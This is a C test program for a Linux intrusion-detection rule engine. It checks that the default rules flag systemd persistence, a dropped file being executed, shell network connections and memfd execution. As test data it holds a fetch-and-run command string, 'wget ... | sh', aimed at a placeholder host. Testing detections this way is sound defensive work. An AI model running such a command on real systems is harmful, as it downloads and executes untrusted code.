#include "rule_event.h"

#include <arpa/inet.h>
#include <assert.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

struct matches {
    bool systemd;
    bool file_exec;
    bool shell_network;
    bool shell_download;
    bool memfd;
    bool memory_network;
};

static void collect(const struct gg_rule_match *match, void *opaque)
{
    struct matches *matches = opaque;
#define IS(name) (match->identifier_size == strlen(name) && \
                  !memcmp(match->identifier, name, strlen(name)))
    if (IS("SYSTEMD_PERSISTENCE_CHANGE")) matches->systemd = true;
    else if (IS("FILE_CHANGE_THEN_EXEC")) matches->file_exec = true;
    else if (IS("SHELL_DOWNLOAD_COMMAND")) matches->shell_download = true;
    else if (IS("SHELL_NETWORK_CONNECTION")) matches->shell_network = true;
    else if (IS("MEMFD_EXECUTION")) matches->memfd = true;
    else if (IS("MEMORY_EXEC_THEN_NETWORK")) matches->memory_network = true;
#undef IS
}

static uint8_t *read_file(const char *path, size_t *size)
{
    FILE *file = fopen(path, "rb");
    long length;
    uint8_t *data;
    assert(file != NULL);
    assert(fseek(file, 0, SEEK_END) == 0);
    length = ftell(file);
    assert(length > 0);
    assert(fseek(file, 0, SEEK_SET) == 0);
    data = malloc((size_t)length);
    assert(data != NULL);
    assert(fread(data, 1, (size_t)length, file) == (size_t)length);
    assert(fclose(file) == 0);
    *size = (size_t)length;
    return data;
}

static struct gg_rule_image *compile_file(const char *path,
                                           size_t expected_rules)
{
    struct gg_diagnostics diagnostics = {0};
    struct gg_syntax_pack *syntax = NULL;
    struct gg_rule_image *image = NULL;
    size_t size;
    uint8_t *source = read_file(path, &size);
    assert(gg_rules_parse(path, source, size, &syntax, &diagnostics) == 0);
    if (gg_rules_compile(syntax, &image, &diagnostics)) {
        size_t index;
        for (index = 0; index < diagnostics.count; index++)
            fprintf(stderr, "%u:%u: %s\n",
                    diagnostics.items[index].location.line,
                    diagnostics.items[index].location.column,
                    diagnostics.items[index].message);
        assert(0);
    }
    assert(gg_rule_image_rule_count(image) == expected_rules);
    gg_syntax_pack_free(syntax);
    free(source);
    return image;
}

static void verify_default_behavior(struct gg_rule_image *image)
{
    struct gg_engine engine;
    struct gg_event_scratch scratch;
    struct gg_event_view view;
    struct matches matches = {0};
    struct file_event file = {
        .timestamp = 1, .process_start_ns = 10, .tgid = 100,
        .type = FILE_CREATE, .inode = 20, .dev = 7, .mode = 0644,
    };
    struct process_event process = {
        .timestamp = 2, .process_start_ns = 20, .tgid = 200,
        .type = PROCESS_EXEC, .executable_inode = 20, .executable_dev = 7,
    };
    struct network_event network = {
        .timestamp = 3, .process_start_ns = 20, .tgid = 200,
        .type = NETWORK_CONNECT, .address_family = AF_INET,
        .port = htons(443),
    };
    assert(gg_engine_init(&engine, image) == 0);

    strcpy(file.path, "/etc/systemd/system");
    strcpy(file.file_name, "evil.service");
    strcpy(file.comm, "bash");
    assert(gg_event_from_file(&file, &view, &scratch) == 0);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 1);
    assert(matches.systemd);

    file.timestamp = 2;
    file.type = FILE_CHMOD;
    file.mode = 0755;
    strcpy(file.path, "/tmp/chmod-target");
    file.file_name[0] = 0;
    assert(gg_event_from_file(&file, &view, &scratch) == 0);
    assert(gg_engine_observe(&engine, &view, collect, &matches) == 0);

    strcpy(process.comm, "systemd-executo");
    strcpy(process.executable_name, "systemd-executor");
    strcpy(process.filename, "/proc/self/fd/12");
    assert(gg_event_from_process(&process, &view, &scratch) == 0);
    assert(gg_engine_observe(&engine, &view, collect, &matches) == 0);

    file.timestamp = 10;
    file.type = FILE_CREATE;
    file.inode = 30;
    strcpy(file.path, "/tmp");
    strcpy(file.file_name, "payload");
    assert(gg_event_from_file(&file, &view, &scratch) == 0);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 0);
    process.timestamp = 11;
    process.executable_inode = 30;
    strcpy(process.comm, "payload");
    strcpy(process.executable_name, "payload");
    strcpy(process.filename, "/tmp/payload");
    assert(gg_event_from_process(&process, &view, &scratch) == 0);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 1);
    assert(matches.file_exec);

    struct gg_process_context shell = {
        .name = {(const uint8_t *)"sh", 2},
        .path = {(const uint8_t *)"/usr/bin/sh", sizeof("/usr/bin/sh") - 1},
        .command_line = {(const uint8_t *)"sh -c wget https://example.invalid/file",
                         sizeof("sh -c wget https://example.invalid/file") - 1},
    };
    strcpy(process.filename, "/usr/bin/sh");
    process.timestamp = 12;
    assert(gg_event_from_process(&process, &view, &scratch) == 0);
    gg_event_apply_process_context(&view, &shell);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 0);
    assert(!matches.shell_download);

    const char piped[] = "sh -c wget https://example.invalid/file | sh";
    shell.command_line = (struct gg_string_view){(const uint8_t *)piped, sizeof(piped) - 1};
    process.timestamp++;
    assert(gg_event_from_process(&process, &view, &scratch) == 0);
    gg_event_apply_process_context(&view, &shell);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 1);
    assert(matches.shell_download);

    strcpy(network.comm, "sh");
    network.timestamp = 14;
    assert(inet_pton(AF_INET, "192.0.2.10", network.address) == 1);
    assert(gg_event_from_network(&network, &view, &scratch) == 0);
    gg_event_apply_process_context(&view, &shell);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 0);
    assert(!matches.shell_network);

    shell.path = (struct gg_string_view){(const uint8_t *)"/tmp/sh", sizeof("/tmp/sh") - 1};
    network.timestamp++;
    assert(gg_event_from_network(&network, &view, &scratch) == 0);
    gg_event_apply_process_context(&view, &shell);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 1);
    assert(matches.shell_network);

    process.timestamp = 20;
    process.tgid = 300;
    process.process_start_ns = 30;
    process.executable_inode = 40;
    process.executable_dev = 7;
    strcpy(process.comm, "memfd:test");
    strcpy(process.executable_name, "memfd:test");
    strcpy(process.filename, "/memfd:test");
    assert(gg_event_from_process(&process, &view, &scratch) == 0);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 1);
    assert(matches.memfd);
    network.timestamp = 21;
    network.tgid = 300;
    network.process_start_ns = 30;
    strcpy(network.comm, "memfd:test");
    assert(gg_event_from_network(&network, &view, &scratch) == 0);
    assert(gg_engine_observe(&engine, &view, collect, &matches) >= 1);
    assert(matches.memory_network);

    gg_engine_destroy(&engine);
}

int main(int argc, char **argv)
{
    assert(argc == 2);
    struct gg_rule_image *image = compile_file(argv[1], 12);
    verify_default_behavior(image);
    gg_rule_image_free(image);
    gg_rule_image_free(compile_file("rules/examples/file.ggr", 1));
    gg_rule_image_free(compile_file("rules/examples/process.ggr", 1));
    gg_rule_image_free(compile_file("rules/examples/network.ggr", 1));
    gg_rule_image_free(compile_file("rules/examples/cross-sensor.ggr", 1));
    puts("PASS: GGR V1 default and example rules compile and detect");
    return 0;
}
